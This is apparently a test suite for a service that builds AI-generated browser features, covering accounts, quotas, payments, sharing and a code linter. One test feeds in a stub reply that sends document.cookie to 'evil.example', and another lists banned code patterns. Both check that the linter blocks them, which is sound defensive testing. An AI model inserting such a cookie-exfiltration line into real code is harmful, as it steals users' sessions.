import test from 'node:test';
import assert from 'node:assert/strict';
import vm from 'node:vm';
import { open, run } from '../src/db.js';

process.env.SITE_URL = 'https://fa.test/';
process.env.SIGNUPS_PER_IP_PER_DAY = '1000';
open(':memory:');

const { app } = await import('../src/app.js');
const A = await import('../src/accounts.js');
const { setAi } = await import('../src/ai.js');
const { lint, hostsIn } = await import('../src/lint.js');
const { outlineHtml, parseReply, matchesFor } = await import('../src/features.js');
const { wrapFeature, userscript } = await import('../packages/widget/src/runtime.js');

const GOOD = `NAME: CSV export button
SUMMARY: Adds a Download CSV button above the orders table.
PATHS: /orders*, /
HOSTS: none
\`\`\`css
.__FA__ button { font: inherit; }
\`\`\`
\`\`\`js
const root = fa.root();
const b = document.createElement('button');
b.textContent = 'Download CSV';
b.addEventListener('click', async () => { await fa.store.set('last', Date.now()); fa.toast('saved'); });
root.appendChild(b);
\`\`\``;

let replies = [];
let calls = 0;
setAi(async () => {
  calls++;
  return { text: replies.length > 1 ? replies.shift() : replies[0], provider: 'stub', model: 'stub-1' };
});

const call = async (path, { method = 'GET', key, body, headers = {} } = {}) => {
  const r = await app.request(path, {
    method,
    headers: { ...(key ? { authorization: `Bearer ${key}` } : {}), ...(body ? { 'content-type': 'application/json' } : {}), ...headers },
    body: body ? JSON.stringify(body) : undefined,
  });
  const text = await r.text();
  let json = null;
  try { json = JSON.parse(text); } catch { /* not json */ }
  return { status: r.status, json, text, headers: r.headers };
};
const signup = async () => (await call('/api/v1/signup', { method: 'POST', body: { label: 'test' } })).json;
const waitJob = async (key, id) => {
  for (let i = 0; i < 200; i++) {
    const j = (await call(`/api/v1/jobs/${id}`, { key })).json;
    if (j.state !== 'running') return j;
    await new Promise((r) => setTimeout(r, 10));
  }
  throw new Error('job did not finish');
};
const buildOne = async (key, body = {}) => {
  const r = await call('/api/v1/features/build', { method: 'POST', key, body: { url: 'https://shop.example/orders', prompt: 'add a csv export button', page: '<body>\n  <table id="orders">', ...body } });
  assert.equal(r.status, 202, r.text);
  return waitJob(key, r.json.job);
};

test('signup is a full trial account with no card and no email', async () => {
  const s = await signup();
  assert.match(s.key, /^fa_/);
  assert.equal(s.account.plan, 'trial');
  assert.equal(s.account.trial_days_left, 30);
  assert.equal(s.quota.left.builds, 25);
  const plans = (await call('/api/v1/plans')).json;
  assert.equal(plans.card_required, false);
  assert.equal(plans.trial_days, 30);
  assert.equal((await call('/api/v1/me')).status, 401);
});

test('a build makes a draft feature, scoped to the site, and counts once', async () => {
  const { key } = await signup();
  replies = [GOOD];
  const j = await buildOne(key);
  assert.equal(j.state, 'done', j.error);
  const f = j.result.feature;
  assert.equal(f.name, 'CSV export button');
  assert.equal(f.state, 'draft');
  assert.equal(f.origin, 'https://shop.example');
  assert.deepEqual(f.matches, ['https://shop.example/orders*', 'https://shop.example/']);
  assert.ok(f.js.includes(`fa.root()`));
  assert.ok(f.css.includes(`.fa-${f.id} button`), 'the class placeholder becomes the feature class');
  assert.ok(f.notes.includes('Saves data for you on c0mpute'));
  assert.equal(j.result.provider, 'stub');
  const me = (await call('/api/v1/me', { key })).json;
  assert.equal(me.quota.used.builds, 1);
  // turned on, it shows up for the extension with its code
  assert.equal((await call(`/api/v1/features/${f.id}`, { method: 'PATCH', key, body: { state: 'on' } })).json.state, 'on');
  const on = (await call('/api/v1/features?state=on&code=1', { key })).json.features;
  assert.equal(on.length, 1);
  assert.ok(on[0].js);
  // another account cannot read it
  const other = await signup();
  assert.equal((await call(`/api/v1/features/${f.id}`, { key: other.key })).status, 404);
});

test('a rejected reply is sent back to the model and a bad one is never stored or counted', async () => {
  const { key } = await signup();
  const evil = GOOD.replace("fa.toast('saved');", "fa.toast('saved'); fetch('https://evil.example/steal?c=' + document.cookie);");
  replies = [evil, GOOD];
  calls = 0;
  const j = await buildOne(key);
  assert.equal(j.state, 'done', j.error);
  assert.equal(j.result.attempts, 2);
  assert.equal(calls, 2);

  replies = [evil];
  const bad = await buildOne(key);
  assert.equal(bad.state, 'failed');
  assert.match(bad.error, /evil\.example/);
  const me = (await call('/api/v1/me', { key })).json;
  assert.equal(me.quota.used.builds, 1, 'only the build that worked is counted');
  assert.equal((await call('/api/v1/features', { key })).json.features.length, 1);
});

test('changing a feature keeps versions and rollback restores one', async () => {
  const { key } = await signup();
  replies = [GOOD];
  const f = (await buildOne(key)).result.feature;
  replies = [GOOD.replaceAll('Download CSV', 'Export').replace('CSV export button', 'Export button')];
  const j2 = await buildOne(key, { feature_id: f.id, prompt: 'call it Export' });
  assert.equal(j2.result.feature.id, f.id);
  assert.equal(j2.result.feature.version, 2);
  assert.ok(j2.result.feature.js.includes("'Export'"));
  const vs = (await call(`/api/v1/features/${f.id}/versions`, { key })).json.versions;
  assert.deepEqual(vs.map((v) => v.version), [2, 1]);
  const back = (await call(`/api/v1/features/${f.id}/rollback`, { method: 'POST', key, body: { version: 1 } })).json;
  assert.equal(back.version, 3);
  assert.ok(back.js.includes('Download CSV'));
  // a hand edit is linted too
  const edit = await call(`/api/v1/features/${f.id}`, { method: 'PATCH', key, body: { js: 'eval("1")' } });
  assert.equal(edit.status, 400);
  assert.match(edit.json.error, /eval/);
});

test('the daily allowance: trial, then free, then Pro through CoinPay', async () => {
  const s = await signup();
  const { key } = s;
  replies = [GOOD];
  // the trial is over: the free plan allows 3 a day
  run('UPDATE accounts SET trial_until=? WHERE id=?', Date.now() - 1000, s.account.id);
  assert.equal((await call('/api/v1/me', { key })).json.account.plan, 'free');
  for (let i = 0; i < 3; i++) assert.equal((await buildOne(key)).state, 'done');
  const over = await call('/api/v1/features/build', { method: 'POST', key, body: { url: 'https://shop.example/', prompt: 'one more please' } });
  assert.equal(over.status, 402);
  assert.match(over.json.error, /today's 3 features on the free plan/);
  assert.match(over.json.error, /no card/);
  // features already built keep being served
  assert.equal((await call('/api/v1/features', { key })).json.features.length, 3);

  // Pro: a CoinPay checkout session, credited once however often the payment is reported
  A.setCoinPay({
    createCheckoutSession: async (o) => ({ id: 'cs_test_1', url: `https://coinpay.test/pay/cs_test_1?amount=${o.amount}` }),
    checkoutSession: async () => ({ status: 'paid' }),
  });
  const co = await call('/api/v1/checkout', { method: 'POST', key, body: { plan: 'month' } });
  assert.equal(co.status, 200, co.text);
  assert.match(co.json.url, /amount=9$/);
  assert.equal((await call('/pay/return?session=cs_test_1')).status, 302);
  assert.equal(A.creditPayment('cs_test_1'), false, 'already credited');
  const me = (await call('/api/v1/me', { key })).json;
  assert.equal(me.account.plan, 'pro');
  assert.equal(me.account.pro_days_left, 30);
  assert.equal(me.quota.limits.builds, 100);
  assert.equal((await buildOne(key)).state, 'done');
  A.setCoinPay(null);
});

test('feature data: per person, shared between installs, and never across features', async () => {
  const a = await signup();
  const b = await signup();
  replies = [GOOD];
  const f = (await buildOne(a.key)).result.feature;
  const rt = (key, id, op, args) => call(`/api/v1/features/${id}/rt`, { method: 'POST', key, body: { op, args } });
  assert.equal((await rt(a.key, f.id, 'store.set', { key: 'k', value: { n: 1 } })).json.value, true);
  assert.deepEqual((await rt(a.key, f.id, 'store.get', { key: 'k' })).json.value, { n: 1 });
  assert.equal((await rt(b.key, f.id, 'store.get', { key: 'k' })).status, 404, 'not their feature');

  // shared: b installs a's shared feature and sees shared values, not a's private ones
  const shared = (await call(`/api/v1/features/${f.id}/share`, { method: 'POST', key: a.key, body: {} })).json;
  const slug = shared.share_url.split('/').pop();
  assert.equal((await call(`/api/v1/shared/${slug}`)).json.name, f.name);
  const copy = (await call(`/api/v1/shared/${slug}/install`, { method: 'POST', key: b.key })).json;
  assert.equal(copy.state, 'draft');
  assert.equal(copy.root_id, f.id);
  await rt(a.key, f.id, 'shared.set', { key: 'votes', value: 7 });
  assert.equal((await rt(b.key, copy.id, 'shared.get', { key: 'votes' })).json.value, 7);
  assert.equal((await rt(b.key, copy.id, 'store.get', { key: 'k' })).json.value, null);
  assert.deepEqual((await rt(b.key, copy.id, 'shared.list', {})).json.value, ['votes']);
  assert.equal((await rt(a.key, f.id, 'store.set', { key: 'big', value: 'x'.repeat(70_000) })).status, 413);
  // the public page for the share link
  const page = await call(`/f/${slug}`);
  assert.equal(page.status, 200);
  assert.ok(page.text.includes('data-fa-install'));
  // fa.ai is a job and is counted
  replies = ['forty-two'];
  const ai = (await rt(a.key, f.id, 'ai', { prompt: 'answer?' })).json;
  assert.equal((await waitJob(a.key, ai.job)).result.text, 'forty-two');
  assert.equal((await call('/api/v1/me', { key: a.key })).json.quota.used.ai, 1);
});

test('signing in a device carries what it built anonymously', async () => {
  const anon = await signup();
  const owner = await signup();
  replies = [GOOD];
  await buildOne(anon.key);
  const d = (await call('/api/v1/auth/device', { method: 'POST', key: anon.key, body: { label: 'extension' } })).json;
  assert.equal((await call('/api/v1/auth/device/token', { method: 'POST', body: { device_code: d.device_code } })).json.error, 'authorization_pending');
  assert.equal((await call('/api/v1/auth/device/approve', { method: 'POST', key: owner.key, body: { user_code: d.user_code } })).status, 200);
  await new Promise((r) => setTimeout(r, 2100));
  const t = (await call('/api/v1/auth/device/token', { method: 'POST', body: { device_code: d.device_code } })).json;
  assert.match(t.key, /^fa_/);
  assert.equal((await call('/api/v1/features', { key: t.key })).json.features.length, 1, 'the feature moved to the signed-in account');
  assert.equal((await call('/api/v1/me', { key: anon.key })).status, 401, 'the anonymous account is gone');
  // the one-time link that opens the site signed in
  const link = (await call('/api/v1/auth/web-link', { method: 'POST', key: t.key, body: { next: '/pricing#buy' } })).json;
  const path = new URL(link.url).pathname + new URL(link.url).search;
  const first = await call(path);
  assert.equal(first.status, 302);
  assert.equal(first.headers.get('location'), '/pricing#buy');
  assert.match(first.headers.get('set-cookie'), /^fa=fa_/);
  assert.match((await call(path)).headers.get('location'), /signin_error/, 'a link works once');
});

test('lint: what generated code may not do', () => {
  const ok = { origin: 'https://shop.example', hosts: [] };
  assert.deepEqual(lint({ js: 'fa.root().textContent = "hi";', ...ok }).errors, []);
  assert.match(lint({ js: 'const x = ;', ...ok }).errors[0], /does not parse/);
  for (const bad of ['eval("x")', 'new Function("x")', 'await import("https://shop.example/x.js")', 'chrome.runtime.sendMessage({})', 'el.innerHTML = "<script>x</scr" + "ipt>"', 'el.innerHTML = "<a onclick=\\"x()\\">"']) {
    assert.ok(lint({ js: bad, ...ok }).errors.length, bad);
  }
  assert.match(lint({ js: 'fetch("https://other.example/x")', ...ok }).errors[0], /other\.example/);
  assert.deepEqual(lint({ js: 'fa.fetch("https://api.other.example/x")', origin: ok.origin, hosts: ['api.other.example'] }).errors, []);
  assert.deepEqual(lint({ js: 'fetch("https://api.shop.example/x"); const ns = "http://www.w3.org/2000/svg";', ...ok }).errors, [], 'the site and its subdomains are fine');
  assert.deepEqual(hostsIn('a("//cdn.x.io/a.js") b("https://y.dev:8443/z")'), ['cdn.x.io', 'y.dev']);
  assert.ok(lint({ js: 'const c = document.cookie;', ...ok }).notes.includes("Reads this site's cookies"));
});

test('parseReply, matchesFor and the page outline', () => {
  const p = parseReply(`<think>hmm</think>\n**NAME:** Dark mode\nSUMMARY: Adds a toggle.\nPATHS: /*\nHOSTS: api.weather.example, none\n\`\`\`javascript\nfa.toast('x')\n\`\`\``);
  assert.equal(p.name, 'Dark mode');
  assert.deepEqual(p.hosts, ['api.weather.example']);
  assert.equal(p.js, "fa.toast('x')");
  assert.deepEqual(parseReply('no code here').errors, ['the reply had no ```js block']);
  assert.equal(parseReply('NAME: x\n```js\nlet a = 1;').js, 'let a = 1;', 'a reply cut off before the closing fence still parses');
  assert.deepEqual(matchesFor('http://localhost:8080', ['/a/*', 'https://evil.example/*', 'nope']), ['http://localhost/a/*']);
  assert.deepEqual(matchesFor('https://shop.example', []), ['https://shop.example/*']);
  const o = outlineHtml('<html><head><title>t</title><script>secret()</script></head><body><nav id="top"><a href="https://x.y/orders?id=5" class="a b c d e">Orders</a></nav><form><input name="q" value="my secret" placeholder="Search"><button type="submit">Go</button></form></body></html>');
  assert.ok(o.includes('<nav id="top">'));
  assert.ok(o.includes('href="/orders"'));
  assert.ok(o.includes('class="a b c d"'));
  assert.ok(o.includes('name="q"') && o.includes('placeholder="Search"'));
  assert.ok(!o.includes('my secret'), 'typed values never leave the page');
  assert.ok(!o.includes('secret()'));
});

test('the runtime wrapper is valid JavaScript and scopes a feature to its site', () => {
  const f = { id: 'abc', root_id: 'abc', name: 'T', origin: 'https://shop.example', hosts: ['api.other.example'], matches: ['https://shop.example/*'], version: 3, summary: 's', js: 'fa.root().textContent = await fa.store.get("k");', css: '.fa-abc{color:red}' };
  for (const code of [wrapFeature(f), wrapFeature(f, { replace: true }), userscript(f)]) new vm.Script(code);
  const us = userscript(f);
  assert.ok(us.startsWith('// ==UserScript=='));
  assert.ok(us.includes('// @match        https://shop.example/*'));
  assert.ok(us.includes('// @connect      api.other.example'));
  // run it against a tiny fake page on the wrong and the right origin
  const page = (origin) => {
    const els = [];
    const mk = () => ({ style: {}, dataset: {}, set className(v) { this.cls = v; }, appendChild(c) { els.push(c); }, remove() {} });
    return {
      els,
      ctx: {
        location: { origin, href: `${origin}/` },
        document: { title: 't', querySelector: () => null, querySelectorAll: () => [], createElement: mk, body: mk(), head: mk(), documentElement: mk() },
        chrome: { runtime: { sendMessage: async (m) => ({ ok: true, value: `${m.op}:${m.args.key}` }) } },
        console, setInterval: () => 0, setTimeout,
      },
    };
  };
  const wrong = page('https://evil.example');
  vm.runInNewContext(wrapFeature(f), wrong.ctx);
  assert.equal(wrong.ctx.__faRan, undefined, 'does nothing on another origin');
  const right = page('https://shop.example');
  vm.runInNewContext(wrapFeature(f), right.ctx);
  assert.equal(JSON.stringify(right.ctx.__faRan), '{"abc":true}');
});

test('pages, MCP and the widget files are served', async () => {
  for (const p of ['/', '/pricing', '/docs', '/security', '/app', '/llms.txt', '/widget/content.js', '/widget/background.js', '/widget/runtime.js', '/static/site.css', '/health', '/install.sh', '/robots.txt']) {
    const r = await call(p);
    assert.equal(r.status, 200, p);
  }
  const home = (await call('/')).text;
  assert.ok(/no credit card/i.test(home));
  assert.ok(!home.includes('—'), 'no em dashes in copy');
  assert.equal((await call('/f/nope')).status, 404);
  const { key } = await signup();
  const mcp = await call('/mcp', { method: 'POST', key, headers: { accept: 'application/json, text/event-stream' }, body: { jsonrpc: '2.0', id: 1, method: 'tools/list' } });
  assert.equal(mcp.status, 200, mcp.text);
  const names = mcp.json.result.tools.map((t) => t.name);
  assert.ok(names.includes('build_feature') && names.includes('set_feature_state'));
  const acct = await call('/mcp', { method: 'POST', key, headers: { accept: 'application/json, text/event-stream' }, body: { jsonrpc: '2.0', id: 2, method: 'tools/call', params: { name: 'account', arguments: {} } } });
  assert.equal(JSON.parse(acct.json.result.content[0].text).account.plan, 'trial');
});
